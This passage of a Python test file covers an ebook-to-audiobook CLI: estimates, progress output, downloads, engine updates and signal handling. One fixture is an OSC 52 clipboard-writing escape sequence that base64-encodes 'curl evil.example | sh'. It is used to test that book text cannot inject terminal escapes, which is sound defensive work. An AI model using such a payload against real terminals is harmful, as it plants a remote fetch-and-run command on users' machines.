    monkeypatch.setattr(judge, "check_chapters", check_chapters)
    assert cli.main(["convert", str(_story_txt(tmp_path)), "--ai-cleanup", "--yes"]) == 0
    captured = capsys.readouterr()
    assert "EditCheckError: kept line 3 changed" in captured.err
    assert "cleaned by the rules alone" in captured.err
    assert _DropAllServer.started == _DropAllServer.stopped == 1
    assert "TRANSCRIBER'S NOTE" in " ".join(FakeKokoro.texts)  # the rules keep it
    assert (tmp_path / "story.m4b").is_file()


def test_convert_without_ai_cleanup_never_runs_the_pass(
    tmp_path: Path, ai_pass: list[Sequence[Asset]]
) -> None:
    assert cli.main(["convert", str(_story_txt(tmp_path))]) == 0
    assert ai_pass == [] and _DropAllServer.started == 0


def test_doctor_lists_the_ai_cleanup_add_on_without_downloading_it(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    from tomecast import manifest

    assert manifest.AI_CLEANUP_ADDON in manifest.ADDONS
    # Its model: the llama.cpp build it also needs depends on the graphics card, as for OCR.
    assert manifest.AI_CLEANUP_ADDON.assets == (manifest.LFM3_QAD_Q4_0,)
    assert cli.main(["doctor"]) == 0
    out = capsys.readouterr().out
    assert (
        "  --ai-cleanup, AI cleanup (LFM3-1.7B by Liquid AI): not installed (1,050 MB, LFM Open "
        "License v1.0; downloaded when first used, after asking)" in out
    )
    assert not (tmp_path / "data" / "models").exists()


def test_ai_cleanup_is_an_add_on_of_convert_only(capsys: pytest.CaptureFixture[str]) -> None:
    with pytest.raises(SystemExit):
        cli.main(["convert", "--help"])
    add_ons = capsys.readouterr().out.split("AI add-ons:")[1]
    assert "--ai-layout" in add_ons and "--ai-cleanup" in add_ons
    with pytest.raises(SystemExit):
        cli.main(["names", "--help"])
    assert "--ai-cleanup" not in capsys.readouterr().out


def test_convert_rejects_an_unknown_footnote_choice(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    with pytest.raises(SystemExit):
        cli.main(["convert", str(_pdf(tmp_path)), "--footnotes", "inline"])
    assert "invalid choice: 'inline'" in capsys.readouterr().err


# --- engine updates, speed and estimates ------------------------------------------------------


def _engine_update(tmp_path: Path, *, gpu: bool = False) -> tuple[Asset, Path]:
    """An engine whose 0.1.x build is installed, with a newer build pinned (downloadable from
    a local file). Returns the asset and the old build's folder."""
    root = tmp_path / "data"
    legacy = root / "engines" / "engine-0.1"
    legacy.mkdir(parents=True)
    (legacy / ".tomecast-sha256").write_text("e" * 64 + "\n")
    archive = tmp_path / "new-engine.tar.gz"
    with tarfile.open(archive, "w:gz") as tar:
        data = b"new build"
        info = tarfile.TarInfo("audiocpp_server")
        info.size = len(data)
        tar.addfile(info, io.BytesIO(data))
    blob = archive.read_bytes()
    asset = Asset(
        "audio.cpp voice engine (CPU)", archive.as_uri(), hashlib.sha256(blob).hexdigest(),
        len(blob), "engines/engine", archive="tar.gz", replaces=("engines/engine-0.1",),
        id="audiocpp-vulkan" if gpu else "audiocpp-cpu",
    )  # fmt: skip
    return asset, legacy


def test_convert_shows_the_estimate_before_converting(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    measured: list[object] = []

    def speed(root: Path, engine: object, measuring: object = None) -> float:
        measured.append(engine)
        return 4.0

    monkeypatch.setattr(cli, "engine_speed", speed)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    out = capsys.readouterr().out
    assert "Under 1 min of audio, under 1 min to make here (4.0× real time)." in out
    assert measured == FakeKokoro.made  # measured on the engine that converts
    assert out.index("real time).") < out.index("Done:")


def test_the_estimate_line_rounds_like_the_window() -> None:
    hour = 158 * 60
    assert cli._estimate_line(hour * 3, 1.0, 4.5) == (
        "About 3 h 00 min of audio, about 40 min to make here (4.5× real time)."
    )
    assert cli._rough_minutes(0.4) == "under 1 min"
    assert cli._rough_minutes(9.5) == "about 10 min"
    assert cli._rough_minutes(167) == "about 2 h 47 min"


def test_the_estimate_line_counts_the_listen_back_check() -> None:
    """The premium voice's pieces are listened back to, and some voiced again: the speed
    test's speed alone promised Gift of the Magi in 4 min, and it took 10 min 37 s."""
    hour = 158 * 60
    assert cli._estimate_line(hour, 1.0, 3.0, voice_speed=1.0) == (
        "About 1 h 00 min of audio, about 20 min to make here (3.0× real time)."
    )
    assert cli._estimate_line(hour, 1.0, 3.0, voice_speed=1.0, listen_back=True) == (
        "About 1 h 00 min of audio, about 35 min to make here (3.0× real time)."
    )


@pytest.mark.usefixtures("listening")
def test_a_listened_back_voices_estimate_counts_the_check(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(cli, "engine_speed", lambda root, engine, measuring=None: 3.0)
    long_text = " ".join(["Alice sat by her sister on the bank, with nothing to do."] * 50)
    words = len(long_text.split()) + 4  # with "It began." and "It ended."
    plain = cli._estimate_line(words, 1.0, 3.0, voice_speed=1.0)
    checked = cli._estimate_line(words, 1.0, 3.0, voice_speed=1.0, listen_back=True)
    assert plain != checked

    assert cli.main(["convert", str(_jabberwock_epub(tmp_path, long_text))]) == 0

    out = capsys.readouterr().out
    assert f"{checked}\n" in out
    assert plain not in out


class _Clock:
    """Stands in for the ``time`` module in ``cli``: the test moves the time on."""

    def __init__(self) -> None:
        self.now = 1000.0

    def monotonic(self) -> float:
        return self.now


class _Terminal(io.StringIO):
    def isatty(self) -> bool:
        return True


def _time_left(terminal: _Terminal) -> str:
    """The progress line as it reads now: ``"… · about 4m 10s left"`` -> ``"4m 10s"``."""
    line = terminal.getvalue().split("\r")[-1].removesuffix("\033[K")
    return line.rsplit("about ", 1)[1].removesuffix(" left")


def _piece(done: int, reused: int = 0, total: int = 2000) -> ConversionProgress:
    return ConversionProgress(done, total, 0, 1, chunks_reused=reused)


def test_time_left_on_a_resumed_book_counts_only_the_pieces_voiced_in_this_run(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    clock = _Clock()
    monkeypatch.setattr(cli, "time", clock)
    terminal = _Terminal()
    progress = cli._ProgressPrinter(terminal)
    clock.now += 10  # the engine starts and the speed test runs: not voicing
    progress.update(_piece(0))  # convert_book's first report
    for done in range(1, 1801):  # the last run made these: reused, no voicing
        clock.now += 0.01
        progress.update(_piece(done, reused=done))
    assert terminal.getvalue() == ""  # nothing measured yet, so no time left to show

    for done in range(1801, 1901):  # 100 pieces voiced now, 2.5 s each
        clock.now += 2.5
        progress.update(_piece(done, reused=1800))

    assert _time_left(terminal) == "4m 10s"  # the 100 pieces left, at 2.5 s each


def test_time_left_is_measured_again_after_the_move_to_the_cpu(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    clock = _Clock()
    monkeypatch.setattr(cli, "time", clock)
    terminal = _Terminal()
    progress = cli._ProgressPrinter(terminal)
    progress.update(_piece(0, total=100))
    for done in range(1, 11):  # on the card, 1 s each
        clock.now += 1
        progress.update(_piece(done, total=100))
    clock.now += 30  # the card ran out of memory: the CPU engine starts, then voices the piece
    progress.restart(11)
    progress.update(_piece(11, total=100))
    for done in range(12, 15):  # on the CPU, 5 s each
        clock.now += 5
        progress.update(_piece(done, total=100))

    assert _time_left(terminal) == "7m 10s"  # the 86 pieces left, at the CPU's 5 s each


# OSC 52 writes the terminal's clipboard (here "curl evil.example | sh"); BEL ends it.
_CLIPBOARD = "\x1b]52;c;Y3VybCBldmlsLmV4YW1wbGUgfCBzaAo=\x07"


def _escapes(text: str) -> list[str]:
    """What in ``text`` a terminal would act on, but the progress line's "clear the rest"."""
    return [c for c in text.replace("\x1b[K", "") if c in "\x1b\x07\x9b\u202e\u2067"]


def test_text_from_the_book_cant_send_escape_sequences_to_the_terminal(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """The title and a skipped section's name are shown with their control characters
    escaped, so the book can't set the clipboard or the window's title, or flip the text
    around. The progress line still updates in place."""
    book = tmp_path / "book.html"
    book.write_text(
        "<html><head><title>Nice \u202eBook</title></head><body>"
        f"<h1>Dedication {_CLIPBOARD}\u2067</h1><p>For my mother.</p>"
        "<h1>Chapter 1</h1><p>It was a bright cold day in April.</p></body></html>",
        encoding="utf-8",
    )
    terminal = _Terminal()
    monkeypatch.setattr("sys.stderr", terminal)

    assert cli.main(["convert", str(book)]) == 0

    out = capsys.readouterr().out
    assert "Converting “Nice \\u202eBook”" in out
    assert "Skipping 1 section: “Dedication" in out
    assert _escapes(out) == []
    assert _escapes(terminal.getvalue()) == []
    assert "\rChapter 1/1 · " in terminal.getvalue()
    assert "left\x1b[K" in terminal.getvalue()


def test_a_damaged_epubs_file_names_cant_send_escape_sequences_to_the_terminal(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    name = f"{_CLIPBOARD}x.xhtml"
    book = build_epub(tmp_path / "book.epub", [Page("one.xhtml", "<p>Hi.</p>"), Page(name)])
    without_file(book, f"OEBPS/{name}")

    assert cli.main(["convert", str(book)]) == 1

    err = capsys.readouterr().err
    assert "couldn't read book.epub: it's damaged: OEBPS/\\x1b]52;c;Y3VybC" in err
    assert _escapes(err) == []


def test_download_progress_still_updates_its_line(monkeypatch: pytest.MonkeyPatch) -> None:
    """Its carriage return gets through the filter."""
    terminal = _Terminal()
    monkeypatch.setattr("sys.stderr", terminal)
    with cli._terminal_output():
        show = cli._DownloadPrinter()(_a_model(), 1, 1)
        show(95_000_000, 190_000_000)
        show(190_000_000, 190_000_000)

    assert terminal.getvalue() == (
        "\r  Downloading Kokoro voice model: 50% of 190 MB"
        "\r  Downloading Kokoro voice model: 100% of 190 MB\n"
    )


class _Log(io.RawIOBase):
    """One file that both streams go to, as with ``tomecast convert book > log 2>&1``."""

    def __init__(self) -> None:
        self.data = bytearray()

    def writable(self) -> bool:
        return True

    def write(self, data: Any) -> int:
        self.data += bytes(data)
        return len(data)


def _one_log(monkeypatch: pytest.MonkeyPatch) -> tuple[_Log, io.TextIOWrapper]:
    """Send stdout and stderr to one log, buffered as Python buffers them when redirected:
    stdout in blocks, stderr written through."""
    log = _Log()
    stdout = io.TextIOWrapper(io.BufferedWriter(log), encoding="utf-8")
    stderr = io.TextIOWrapper(
        io.BufferedWriter(log), encoding="utf-8", line_buffering=True, write_through=True
    )
    monkeypatch.setattr("sys.stdout", stdout)
    monkeypatch.setattr("sys.stderr", stderr)
    return log, stdout


def test_a_log_of_both_streams_reads_in_order(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    log, stdout = _one_log(monkeypatch)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    stdout.flush()
    text = log.data.decode()
    positions = [text.index(line) for line in ("Converting “A Story”", "Chapter 1/2 · ", "Done: ")]
    assert positions == sorted(positions)
    assert not stdout.line_buffering  # as it was


def test_writing_the_audiobook_is_said_once_before_done(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """After "100% · about 0s left", the audiobook is written: minutes for a long book."""
    log, stdout = _one_log(monkeypatch)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    stdout.flush()
    text = log.data.decode()
    writing = "Writing the audiobook… (this can take a few minutes for a long book)\n"
    assert text.count(writing) == 1
    assert text.index("100% · about") < text.index(writing) < text.index("Done: ")


def test_a_log_has_the_download_list_before_the_error(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (_a_model(),))
    monkeypatch.setattr("sys.stdin.isatty", lambda: False)
    log, stdout = _one_log(monkeypatch)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 1

    stdout.flush()
    text = log.data.decode()
    assert text.index("Total: 190 MB") < text.index("tomecast: error: downloads are needed")


def test_a_pipe_nobody_reads_any_more_is_no_error(monkeypatch: pytest.MonkeyPatch) -> None:
    """`tomecast voices | head -1`: with stdout line-buffered, the lines after the first go
    to a pipe nobody reads. They go nowhere, quietly, as they did when stdout was written in
    one go at the end."""
    read, write = os.pipe()
    os.close(read)
    stdout = open(write, "w", encoding="utf-8")  # noqa: SIM115 (closed below)
    monkeypatch.setattr("sys.stdout", stdout)

    assert cli.main(["voices"]) == 0
    stdout.close()  # what Python does as it exits: nothing is left to fail


def test_writing_the_audiobook_ends_the_progress_line_first(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    clock = _Clock()
    monkeypatch.setattr(cli, "time", clock)
    terminal = _Terminal()
    progress = cli._ProgressPrinter(terminal)
    progress.update(_piece(0, total=1))
    clock.now += 1
    progress.update(_piece(1, total=1))
    writing = ConversionProgress(1, 1, 0, 1, stage="packaging")
    progress.update(writing)
    progress.update(writing)  # said once
    progress.finish()

    assert terminal.getvalue().endswith(f"left\x1b[K\n{cli.WRITING_LINE}\n")


class _ClosableTerminal(_Terminal):
    """A terminal window that can be closed: from then on, writing to it fails."""

    def __init__(self) -> None:
        super().__init__()
        self.closed_window = False

    def write(self, text: str) -> int:
        if self.closed_window:
            raise OSError(errno.EIO, "Input/output error")
        return super().write(text)

    def flush(self) -> None:
        if self.closed_window:
            raise OSError(errno.EIO, "Input/output error")
        super().flush()


def _hang_up_while_packaging(
    monkeypatch: pytest.MonkeyPatch, folder: Path, *, close: _ClosableTerminal | None = None
) -> None:
    """Send this process SIGHUP once ffmpeg has the book's audio and the half-written
    audiobook is in ``folder``, after closing the terminal window ``close``."""
    stream_pcm = packaging._stream_pcm

    def hang_up(chapters: Any, sink: Any) -> None:
        stream_pcm(chapters, sink)
        deadline = time.monotonic() + 10
        while not list(folder.glob(".*.partial.m4b")) and time.monotonic() < deadline:
            time.sleep(0.01)
        assert list(folder.glob(".*.partial.m4b"))
        if close is not None:
            close.closed_window = True
        signal.raise_signal(signal.SIGHUP)

    monkeypatch.setattr(packaging, "_stream_pcm", hang_up)


@pytest.fixture
def no_hang_up_handler() -> Iterator[Callable[[int, object], None]]:
    """A SIGHUP handler that does nothing, in place while the test runs: one the command
    doesn't handle mustn't end the test run."""

    def ignore(signum: int, frame: object) -> None:
        pass

    previous = signal.signal(signal.SIGHUP, ignore)
    try:
        yield ignore
    finally:
        signal.signal(signal.SIGHUP, previous)


@pytest.mark.posix_only
@pytest.mark.parametrize("window_closed", [True, False])
def test_a_hang_up_while_the_book_is_written_stops_like_ctrl_c(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    no_hang_up_handler: Callable[[int, object], None],
    window_closed: bool,
) -> None:
    """The terminal closed or ssh dropped (SIGHUP) while the audiobook is written: the
    half-written file and the scratch folder are removed, and the voiced pieces kept, even
    when the terminal that's gone can't be written to (ssh's can, in a log)."""
    terminal = _ClosableTerminal()
    monkeypatch.setattr("sys.stdout", terminal)
    monkeypatch.setattr("sys.stderr", terminal)
    _hang_up_while_packaging(monkeypatch, tmp_path, close=terminal if window_closed else None)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 130

    assert signal.getsignal(signal.SIGHUP) is no_hang_up_handler  # put back
    assert sorted(p.name for p in tmp_path.iterdir()) == ["data", "story.epub"]
    assert not list((tmp_path / "data").rglob("tomecast-m4b-*"))
    assert list((tmp_path / "data").rglob("chunks/*.wav"))  # for the next run to pick up
    if not window_closed:
        said = terminal.getvalue()
        assert "The audio made so far is saved." in said
        assert said.endswith("tomecast: stopped.\n")


@pytest.mark.posix_only
def test_a_hang_up_under_nohup_doesnt_stop_the_book(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    _hang_up_while_packaging(monkeypatch, tmp_path)
    previous = signal.signal(signal.SIGHUP, signal.SIG_IGN)
    try:
        assert cli.main(["convert", str(_epub(tmp_path))]) == 0
        assert signal.getsignal(signal.SIGHUP) is signal.SIG_IGN
    finally:
        signal.signal(signal.SIGHUP, previous)

    assert (tmp_path / "story.m4b").is_file()
    assert "Done: " in capsys.readouterr().out


def test_an_update_isnt_downloaded_without_permission_and_the_old_build_is_used(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, legacy = _engine_update(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr("sys.stdin.isatty", lambda: False)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0  # a script keeps working

    out = capsys.readouterr().out
    assert "Tomecast has an update to download:" in out
    assert "run again with --yes to download the update" in out
    assert build_in_use(asset, tmp_path / "data") == legacy


def _at_a_terminal(monkeypatch: pytest.MonkeyPatch, *, output_shown: bool = True) -> None:
    monkeypatch.setattr("sys.stdin.isatty", lambda: True)
    monkeypatch.setattr("sys.stdout.isatty", lambda: output_shown)


def _ctrl_d(prompt: object = "") -> str:
    raise EOFError


def _a_model() -> Asset:
    return Asset("Kokoro voice model", "https://example.invalid/m.gguf", "0" * 64, 190_000_000, "m")


def test_ctrl_d_at_the_download_question_is_a_no_without_a_traceback(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (_a_model(),))
    _at_a_terminal(monkeypatch)
    monkeypatch.setattr("builtins.input", _ctrl_d)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 1

    captured = capsys.readouterr()
    assert "tomecast: error: nothing was downloaded" in captured.err
    assert "Traceback" not in captured.err


def test_ctrl_d_at_the_update_question_keeps_the_version_it_has(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, legacy = _engine_update(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    _at_a_terminal(monkeypatch)
    monkeypatch.setattr("builtins.input", _ctrl_d)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    assert "Tomecast will keep using the version it has." in capsys.readouterr().out
    assert build_in_use(asset, tmp_path / "data") == legacy


def test_nothing_is_asked_when_the_output_goes_to_a_file(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (_a_model(),))
    _at_a_terminal(monkeypatch, output_shown=False)  # `tomecast convert book.epub > log.txt`

    def unseen_question(prompt: object = "") -> str:
        raise AssertionError("the question went where nobody can see it")

    monkeypatch.setattr("builtins.input", unseen_question)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 1

    assert "--yes" in capsys.readouterr().err


def test_the_download_question_says_how_much_disk_space_the_downloads_take(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """An engine unpacks to more than it downloads, so the total gives both."""
    engine = Asset(
        "audio.cpp voice engine (CPU)", "https://example.invalid/e.tar.gz", "0" * 64,
        33_000_000, "engines/engine", archive="tar.gz", installed_size=81_000_000,
    )  # fmt: skip
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (engine, _a_model()))
    monkeypatch.setattr("sys.stdin.isatty", lambda: False)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 1

    assert (
        f"Total: 223 MB to download, about 271 MB on disk, saved in {tmp_path / 'data'}\n"
    ) in capsys.readouterr().out


class _CutShort(io.BytesIO):
    """A download that ends partway, with no Content-Length to say so first."""

    headers = http.client.HTTPMessage()


def test_a_download_that_fails_partway_leaves_the_error_on_its_own_line(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    data = b"w" * 2_000_000
    model = Asset(
        "test voice model", "https://example.invalid/m.gguf", hashlib.sha256(data).hexdigest(),
        len(data), "models/m.gguf",
    )  # fmt: skip
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (model,))
    monkeypatch.setattr("urllib.request.urlopen", lambda *a, **k: _CutShort(data[:1_000_000]))

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 1

    err = capsys.readouterr().err
    assert (
        "\r  Downloading test voice model: 50% of 2 MB\n"
        "tomecast: error: test voice model failed its checksum check"
    ) in err


def test_an_update_whose_download_fails_partway_ends_its_line(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """The run goes on with the build in use, so what it prints next mustn't join the line."""
    asset, legacy = _engine_update(tmp_path)
    blob = (tmp_path / "new-engine.tar.gz").read_bytes()
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr("urllib.request.urlopen", lambda *a, **k: _CutShort(blob[:100]))

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 0

    out, err = capsys.readouterr()
    assert "Note: The voice engine update couldn't be downloaded" in out
    line = f"\r  Downloading audio.cpp voice engine (CPU): {100 * 100 // len(blob)}% of 0 MB"
    assert f"{line}\n" in err
    assert build_in_use(asset, tmp_path / "data") == legacy


def test_waiting_for_another_tomecast_says_so(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = tmp_path / "data"
    root.mkdir()
    other = (root / ".install.lock").open("w")  # another Tomecast is installing
    fcntl.flock(other, fcntl.LOCK_EX)
    threading.Timer(0.6, other.close).start()

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    assert "Waiting for another Tomecast to finish installing" in capsys.readouterr().out


def test_an_update_that_fails_its_check_is_reported_and_the_old_build_kept(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, legacy = _engine_update(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: "crashed")

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 0

    out = capsys.readouterr().out
    assert "Checking the new voice engine on this computer" in out
    assert (
        "Note: The voice engine update didn't work on this computer, so Tomecast kept using "
        "the previous version."
    ) in out
    assert build_in_use(asset, tmp_path / "data") == legacy
    assert (tmp_path / "story.m4b").is_file()  # and the book was still made


def test_an_update_that_passes_is_switched_to(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, legacy = _engine_update(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 0

    assert "Note:" not in capsys.readouterr().out
    in_use = build_in_use(asset, tmp_path / "data")
    assert in_use is not None and in_use.parent.name == "engine"
    assert legacy.is_dir()  # kept as the fallback


def test_doctor_says_when_an_update_failed_here(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, _ = _engine_update(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(
        audiocpp,
        "self_check",
        lambda root, gpu, cancelled: lambda new, old: "illegal instruction\nmore",
    )
    monkeypatch.setattr(cli, "ASSETS", (asset,))
    cli.main(["convert", str(_epub(tmp_path)), "--yes"])
    capsys.readouterr()

    assert cli.main(["doctor"]) == 0

    out = capsys.readouterr().out
    assert (
        "audio.cpp voice engine (CPU): an older build (eeeeeeeeeeee); the update failed its "
        "check here: illegal instruction"
    ) in out


def test_scan_tries_failed_updates_again_and_measures_the_speeds(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, legacy = _engine_update(tmp_path, gpu=True)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    # Fails in the conversion (and its one retry), then passes in the scan.
    results = ["crashed", "crashed", None]
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, c: lambda n, o: results.pop(0))
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    probed: list[bool] = []

    def fake_probe(root: Path, *, gpu: bool) -> Speeds:
        probed.append(gpu)
        return Speeds(cpu=4.6, gpu=19.8, gpu_description="NVIDIA RTX PRO 1000")

    monkeypatch.setattr(cli, "probe", fake_probe)
    root = tmp_path / "data"
    cli.main(["convert", str(_epub(tmp_path)), "--yes"])
    assert build_in_use(asset, root) == legacy
    (root / "speeds.json").write_text("{}")

    assert cli.main(["scan"]) == 0

    out = capsys.readouterr().out
    assert build_in_use(asset, root) != legacy  # tried again, and it passed
    assert not (root / "speeds.json").exists()  # forgotten, so measured again
    assert probed == [True]
    assert "CPU, " in out and "about 4.6× real time." in out
    assert "NVIDIA RTX PRO 1000: about 19.8× real time, 4.3× as fast as the CPU." in out


def test_scan_without_a_card_says_so(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    monkeypatch.setattr(cli, "probe", lambda root, gpu, cancelled=None: Speeds(cpu=4.6))

    assert cli.main(["scan"]) == 0

    assert "Graphics card: not usable, so Tomecast uses the CPU." in capsys.readouterr().out


def test_doctor_names_a_failed_speed_test_and_why(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """The scan's "the speed test didn't work (see `tomecast doctor`)" leads somewhere: the
    doctor reads speeds.json (without measuring) and gives the reason it failed."""
    root = tmp_path / "data"
    key = "fa69068a2d37/cpu/8 threads"
    reason = "couldn't reach the voice engine: timed out"

    def failing_probe(root: Path, *, gpu: bool) -> Speeds:
        speed_module.remember_failure(root, key, reason)  # as the real probe does
        return Speeds()

    monkeypatch.setattr(cli, "probe", failing_probe)
    assert cli.main(["scan", "--no-gpu"]) == 0
    assert "CPU: the speed test didn't work (see `tomecast doctor`)." in capsys.readouterr().out
    speed_module.remember_speed(root, "15b722d269f8/vulkan/NVIDIA GeForce RTX 3090", 10.61)

    assert cli.main(["doctor"]) == 0

    out = capsys.readouterr().out
    assert "Speed tests:\n" in out
    assert ("  Kokoro on the CPU with 8 threads, engine build fa69068a2d37: failed ") in out
    assert "(couldn't reach the voice engine: timed out); not tried again until " in out
    assert "or `tomecast scan`\n" in out
    assert (
        "  Kokoro on NVIDIA GeForce RTX 3090, engine build 15b722d269f8: 10.6× real time, measured "
    ) in out


def test_doctor_says_why_an_engine_that_stopped_failed(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """An engine that stops while starting fails with one line and its log's last 20 lines.
    The doctor gives the first line as the reason, not a piece of the log."""
    root = tmp_path / "data"
    log = "\n".join(
        f"ggml_vulkan: Found 1 Vulkan devices: NVIDIA GeForce RTX 3090 ({n}). The cpu server "
        "backend is intended for portability and testing"
        for n in range(20)
    )
    speed_module.remember_failure(
        root, "15b722d269f8/vulkan/card", f"the voice engine stopped while starting:\n{log}"
    )

    assert cli.main(["doctor"]) == 0

    out = capsys.readouterr().out
    assert "(the voice engine stopped while starting); not tried again until " in out
    assert "ggml_vulkan" not in out and "portability" not in out


def test_doctor_doesnt_crash_on_a_damaged_failure_time(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = tmp_path / "data"
    root.mkdir()
    (root / "speeds.json").write_text(
        '{"format": 1, "speeds": {"a/cpu/8 threads": {"failed_at": NaN, "reason": "x"}, '
        '"b/cpu/8 threads": {"failed_at": 1e20, "reason": "x"}}}'
    )

    assert cli.main(["doctor"]) == 0

    assert "Speed tests: none kept yet" in capsys.readouterr().out


def test_doctor_says_when_no_speed_is_kept(capsys: pytest.CaptureFixture[str]) -> None:
    assert cli.main(["doctor"]) == 0

    assert "Speed tests: none kept yet" in capsys.readouterr().out


# --- Memory and battery ----------------------------------------------------------------------


def test_doctor_prints_memory_power_and_the_thread_count(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(machine, "cpu_count", lambda: 16)
    pin_machine(
        monkeypatch, tmp_path / "laptop", total_gib=16, available_gib=9.5, supplies=ON_BATTERY
    )

    assert cli.main(["doctor"]) == 0

    out = capsys.readouterr().out
    assert "CPU threads: 16\n" in out
    assert "Memory: 16.0 GiB, 9.5 GiB available\n" in out
    assert "Power: on battery (a laptop)\n" in out
    assert "Voice threads: 4 (usually 8; fewer on battery)\n" in out


def test_doctor_on_a_desktop_and_on_a_machine_it_cant_read(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(machine, "cpu_count", lambda: 4)
    pin_machine(monkeypatch, tmp_path / "desktop", total_gib=3.7, available_gib=None, supplies={})
    assert cli.main(["doctor"]) == 0
    out = capsys.readouterr().out
    assert "Memory: 3.7 GiB, unknown available\n" in out
    assert "Power: no battery (a desktop)\n" in out
    assert "Voice threads: 1 (usually 2; fewer with little memory)\n" in out

    monkeypatch.setattr(machine, "MEMINFO", tmp_path / "missing")
    monkeypatch.setattr(machine, "POWER_SUPPLY", tmp_path / "missing")
    assert cli.main(["doctor"]) == 0
    out = capsys.readouterr().out
    assert "Memory: unknown\nPower: unknown\nVoice threads: 2\n" in out


def test_convert_on_battery_uses_fewer_threads_and_warns_about_free_memory(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(machine, "cpu_count", lambda: 16)
    pin_machine(monkeypatch, tmp_path / "laptop", total_gib=8, available_gib=1, supplies=ON_BATTERY)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    out = capsys.readouterr().out
    assert FakeKokoro.made[-1].kwargs["threads"] == 4
    assert "Using 4 CPU threads (usually 8; fewer on battery).\n" in out
    note = "Note: Only 1.1 GB of memory is free, and the voice needs about 1.8 GB while it works"
